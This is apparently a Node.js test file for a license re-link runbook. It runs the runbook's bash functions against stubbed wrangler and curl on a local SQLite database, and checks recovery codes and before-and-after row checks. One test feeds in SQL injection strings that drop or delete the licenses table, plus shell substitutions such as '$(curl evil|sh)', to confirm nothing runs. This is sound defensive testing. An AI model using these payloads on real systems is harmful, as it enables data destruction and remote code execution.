// The re-link runbook in packaging/RELEASING.md ("Re-linking an appliance to its owner"), run
// as written: its bash functions are read from between the relink-runbook markers and run by
// bash, with the requester's values on stdin, curl stubbed, and wrangler stubbed to answer as
// wrangler 4.166 does (its executeRemotely): a `--command` through D1's query API,
// [{results, success, meta}], and a `--file` through the import API, whose answer is a summary
// ("Total queries executed", "Rows written", ...), never the rows a statement changed. The
// stub runs the SQL on a real SQLite file the Worker under test uses too. Hostile values
// must build and run nothing; plain ones do what the runbook says, and a write that does not
// land shows no recovery code. Never --remote.
//
//   node --test worker/test/*.test.mjs   (from the repo root)
import { test, beforeEach, afterEach } from "node:test";
import assert from "node:assert/strict";
import { spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { DatabaseSync } from "node:sqlite";
import worker, { resetCache } from "../src/index.js";
import { pubkeyBlob } from "../src/sshsig.js";
import { MIGRATIONS, SHA, bucket, manifest } from "./fakes.mjs";

const KID = "prod-online-2026-12";
const SERIAL = "TP-20261128-0042";
const serialHash = createHash("sha256").update(`teaport-appliance:${SERIAL}`).digest("hex");

function runbook() {
  const doc = readFileSync(new URL("../../packaging/RELEASING.md", import.meta.url), "utf8");
  const begin = doc.indexOf("<!-- relink-runbook:begin -->"), end = doc.indexOf("<!-- relink-runbook:end -->");
  assert.ok(begin > 0 && end > begin, "the relink-runbook markers in packaging/RELEASING.md");
  const block = /```bash\n([\s\S]*?)```/.exec(doc.slice(begin, end));
  assert.ok(block, "one bash block between the markers");
  return block[1].split("\n").map((l) => l.replace(/^ {4}/, "")).join("\n");
}

// wrangler's two answers, for the stub (node, on the same SQLite file).
const STUB = `
import { DatabaseSync } from "node:sqlite";
import { readFileSync } from "node:fs";
const [db, mode, arg] = process.argv.slice(2);
const d = new DatabaseSync(db);
if (mode === "command") {                    // the query API
  const sql = arg.trim().replace(/;$/, "");
  const st = d.prepare(sql);
  const select = /^\\s*SELECT/i.test(sql);
  const rows = select ? st.all().map((r) => ({ ...r })) : [];
  const changes = select ? 0 : Number(st.run().changes);
  console.log(JSON.stringify([{ results: rows, success: true, meta: { changes, duration: 0.1 } }]));
} else {                                     // the import API: a summary, no rows changed
  if (process.env.NOOP_WRITES !== "1") d.exec(readFileSync(arg, "utf8"));
  console.log(JSON.stringify([{ results: [{ "Total queries executed": 1, "Rows read": 1, "Rows written": 1, "Database size (MB)": "0.01" }],
    success: true, finalBookmark: "00000001", meta: { duration: 1, rows_read: 1, rows_written: 1, size_after: 10000 } }]));
}
`;

let work, dbFile, env;

// The runbook's functions called in turn (`calls`), the requester's values on stdin, in the
// test's directory: {status, out, err, built (the .sql files it wrote), commands (what wrangler
// was asked)}.
function run(calls, stdin, extraEnv = {}) {
  const dir = mkdtempSync(join(work, "run-"));
  const script = `set -u
cd "${dir}"
wrangler() {
  local mode="" arg="" prev="" a
  for a in "$@"; do
    [ "$prev" = --file ] && { mode=file; arg="$a"; }
    [ "$prev" = --command ] && { mode=command; arg="$a"; }
    prev="$a"
  done
  [ -n "$mode" ] || { echo "wrangler: neither --file nor --command: $*" >&2; return 9; }
  printf '%s %s\\n' "$mode" "$(printf '%s' "$arg" | tr '\\n' ' ' | head -c 120)" >> wrangler.log
  "${process.execPath}" "${join(work, "stub.mjs")}" "${dbFile}" "$mode" "$arg"
}
curl() { printf '{"engine":{"eula":{"version":"1.0","sha256":"${SHA}"}}}'; }
${runbook()}
${calls.map((c) => `${c} || exit 3`).join("\n")}
`;
  const p = spawnSync("bash", ["-c", script], { input: stdin, encoding: "utf8", env: { ...process.env, ...extraEnv } });
  const built = readdirSync(dir).filter((f) => f.endsWith(".sql"));
  const log = existsSync(join(dir, "wrangler.log")) ? readFileSync(join(dir, "wrangler.log"), "utf8") : "";
  const files = Object.fromEntries(built.map((f) => [f, readFileSync(join(dir, f), "utf8")]));
  return { status: p.status, out: p.stdout, err: p.stderr, built, files, log };
}

// A D1 for the Worker on the SQLite file the stub writes.
function fileD1(path) {
  const db = new DatabaseSync(path);
  return {
    db,
    prepare(sql) {
      let args = [];
      const st = { bind(...a) { args = a; return st; },
                   async run() { return { success: true, meta: { changes: Number(db.prepare(sql).run(...args).changes) } }; },
                   async first() { return db.prepare(sql).get(...args) ?? null; } };
      return st;
    },
  };
}

beforeEach(async () => {
  resetCache();
  work = mkdtempSync(join(tmpdir(), "teaport-relink-"));
  writeFileSync(join(work, "stub.mjs"), STUB);
  dbFile = join(work, "d1.sqlite");
  const init = new DatabaseSync(dbFile);
  for (const f of readdirSync(MIGRATIONS).filter((n) => n.endsWith(".sql")).sort()) init.exec(readFileSync(new URL(f, MIGRATIONS), "utf8"));
  init.close();
  const k = await crypto.subtle.generateKey({ name: "Ed25519" }, true, ["sign", "verify"]);
  const der = Buffer.from(await crypto.subtle.exportKey("pkcs8", k.privateKey));
  const raw = new Uint8Array(await crypto.subtle.exportKey("raw", k.publicKey));
  env = {
    TOKEN_KEY: "test-token-key-0123456789abcdef-0123", FACTORY_TOKEN: "factory-station-token-0123456789", MAKER_MAX_DAYS: "14",
    LICENSE_SIGNING_KEY: `-----BEGIN PRIVATE KEY-----\n${der.toString("base64").match(/.{1,64}/g).join("\n")}\n-----END PRIVATE KEY-----\n`,
    LICENSE_PUBKEY: `ssh-ed25519 ${Buffer.from(pubkeyBlob(raw)).toString("base64")} ${KID}`, LICENSE_KID: KID, LICENSE_ENGINE_MAJOR: "1",
    DIST: bucket(new Map()), PUBLIC: bucket(new Map([["manifest/stable.json", manifest()]])), DB: fileD1(dbFile),
  };
});
afterEach(() => { env.DB.db.close(); rmSync(work, { recursive: true, force: true }); });

const post = async (path, body, headers = {}) => worker.fetch(new Request(`https://get.teaspoon.tech${path}`,
  { method: "POST", headers: { "cf-connecting-ip": "203.0.113.7", ...headers }, body: JSON.stringify(body) }), env, { waitUntil() {} });
const accept = async (email) => (await (await post("/api/accept", { eula_version: "1.0", eula_sha256: SHA, email, use: "personal",
  method: "tty", installer: "setup:git:0123abcd", owner_use: "personal", device_id: serialHash })).json()).acceptance_id;
async function applianceKey(serial = serialHash) {
  const maker = await (await post("/api/factory", { device_id: serial, installer: "git:0123456789ab" },
                                  { authorization: `Bearer ${env.FACTORY_TOKEN}` })).json();
  const device = "tpdev2-" + "07".repeat(16);
  const doc = await (await post("/api/license", { maker_id: maker.acceptance_id, device })).json();
  return { license_id: doc.payload.license_id, device, secret: doc.link_secret };
}
const keyRow = (lid) => ({ ...env.DB.db.prepare("SELECT * FROM licenses WHERE license_id = ?").get(lid) });

test("hostile values build and run nothing", () => {
  const lines = (...v) => v.join("\n") + "\n";
  const LID = "TPL-0123456789ABCDEFGHJK";
  for (const [call, stdin] of [
    ["relink_key", lines("TPL-X'||'", SERIAL)],
    ["relink_key", lines("TPL-X' OR '1'='1", SERIAL)],
    ["relink_key", lines(LID, "TP-1'; DROP TABLE licenses;--")],
    ["relink_key", lines("$(touch pwned)", SERIAL)],
    ["relink_find", lines(LID, SERIAL, "x';DELETE/**/FROM/**/licenses;--@a.bc")],
    ["relink_find", lines(LID, SERIAL, "$(curl evil|sh)@x.co")],
    ["relink_find", lines(LID, SERIAL, "o'brien@example.com")],
    ["relink_link", lines(LID, SERIAL, "Acc'; DELETE FROM licenses;--")],
    ["relink_link", lines(LID, SERIAL, `maker-${"x".repeat(24)}`)],
    ["relink_recovery", lines("TPL-X'||'", SERIAL)],
    ["relink_unlink", lines(LID, "TP-1' OR '1'='1")],
  ]) {
    const r = run([call], stdin);
    assert.equal(r.status, 3, `${stdin}: the step ends\n${r.err}`);
    assert.deepEqual(r.built, [], `${stdin}: nothing built`);
    assert.equal(r.log, "", `${stdin}: nothing run`);
    assert.ok(!existsSync(join(work, "pwned")) && !existsSync("pwned"));
  }
});

test("a copy wins the link; the recovery code the runbook sets gives it back to the real box", async () => {
  const key = await applianceKey();
  const link = async (acceptance_id, link_secret) => post("/api/license/link", { acceptance_id, license_id: key.license_id, device: key.device, link_secret });
  const handover = async (aid, secret) => {
    const a = await (await link(aid, secret)).json();
    assert.ok(a.link_secret, JSON.stringify(a));
    assert.equal((await link(aid, a.link_secret)).status, 200);
    return a.link_secret;
  };
  const alice = await accept("alice@example.com"), bob = await accept("bob@example.com");
  const copy = await handover(alice, key.secret);     // Alice's box; she copies its secret
  await handover(alice, copy);                         // after the sale, her copy wins
  assert.equal((await link(bob, copy)).status, 403);  // Bob's box (holding `copy`): locked out
  // Support: the key of that serial, then a recovery code, checked by SELECTs on both sides.
  const r = run(["relink_key", "relink_recovery"], `${key.license_id}\n${SERIAL}\n${key.license_id}\n${SERIAL}\n`);
  assert.equal(r.status, 0, r.err);
  assert.match(r.log, /^command SELECT .*\nfile recovery\.sql\ncommand SELECT /m, "SELECT, write, SELECT");
  const code = /this code[^:]*: ([A-Za-z0-9_-]{43})$/m.exec(r.out)[1];
  assert.equal(keyRow(key.license_id).link_secret_hash, createHash("sha256").update(Buffer.from(code, "base64url")).digest("hex"));
  assert.match(keyRow(key.license_id).link_recovery_expires, /^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}Z$/);
  // The copy links nothing now; the code links once, for Bob, and rotates.
  assert.equal((await link(alice, copy)).status, 403);
  await handover(bob, code);
  assert.equal(keyRow(key.license_id).acceptance_id, bob);
  assert.equal((await link(alice, code)).status, 403);
});

test("a write that does not land, or a key the SELECT does not find, shows no code", async () => {
  const key = await applianceKey();
  // Another serial: the SELECT before finds 0 rows, nothing is written.
  const other = run(["relink_recovery"], `${key.license_id}\nTP-20261128-9999\n`);
  assert.equal(other.status, 3);
  assert.match(other.err, /recovery-before\.sql found 0 rows, not 1: stop/);
  assert.doesNotMatch(other.log, /^file /m, "no write");
  assert.doesNotMatch(other.out, /[A-Za-z0-9_-]{43}/, "no code");
  // The write does not land (the import API answers its summary all the same): the SELECT
  // after finds nothing, and no code is shown.
  const before = JSON.stringify(keyRow(key.license_id));
  const lost = run(["relink_recovery"], `${key.license_id}\n${SERIAL}\n`, { NOOP_WRITES: "1" });
  assert.equal(lost.status, 3);
  assert.match(lost.err, /recovery-after\.sql found 0 rows, not 1: stop/);
  assert.doesNotMatch(lost.out, /[A-Za-z0-9_-]{43}/);
  assert.equal(JSON.stringify(keyRow(key.license_id)), before);
  // Landed: the code.
  const ok = run(["relink_recovery"], `${key.license_id}\n${SERIAL}\n`);
  assert.equal(ok.status, 0, ok.err);
  assert.match(ok.out, /this code[^:]*: [A-Za-z0-9_-]{43}$/m);
  assert.match(ok.files["recovery.sql"], /link_recovery_expires = strftime\('%Y-%m-%dT%H:%M:%SZ', 'now', '\+24 hours'\)/);
});

test("the fallback link and unlink check the row before and after", async () => {
  const key = await applianceKey();
  const owner = await accept("owner@example.com");
  const v = `${key.license_id}\n${SERIAL}\n`;
  const found = run(["relink_find"], `${v}owner@example.com\n`);
  assert.equal(found.status, 0, found.err);
  assert.match(found.out, new RegExp(owner));
  // An acceptance of an old license: the SELECT before finds no row, nothing is written.
  env.DB.db.prepare("UPDATE acceptances SET eula_version = '0.9' WHERE id = ?").run(owner);
  const stale = run(["relink_link"], `${v}${owner}\n`);
  assert.equal(stale.status, 3);
  assert.match(stale.err, /link-before\.sql found 0 rows/);
  assert.equal(keyRow(key.license_id).acceptance_id, null);
  env.DB.db.prepare("UPDATE acceptances SET eula_version = '1.0' WHERE id = ?").run(owner);
  const linked = run(["relink_link"], `${v}${owner}\n`);
  assert.equal(linked.status, 0, linked.err);
  assert.equal(keyRow(key.license_id).acceptance_id, owner);
  // A write that does not land: the SELECT after says so.
  const unlinkLost = run(["relink_unlink"], v, { NOOP_WRITES: "1" });
  assert.equal(unlinkLost.status, 3);
  assert.match(unlinkLost.err, /unlink-after\.sql found 0 rows/);
  assert.equal(run(["relink_unlink"], v).status, 0);
  assert.equal(keyRow(key.license_id).acceptance_id, null);
});
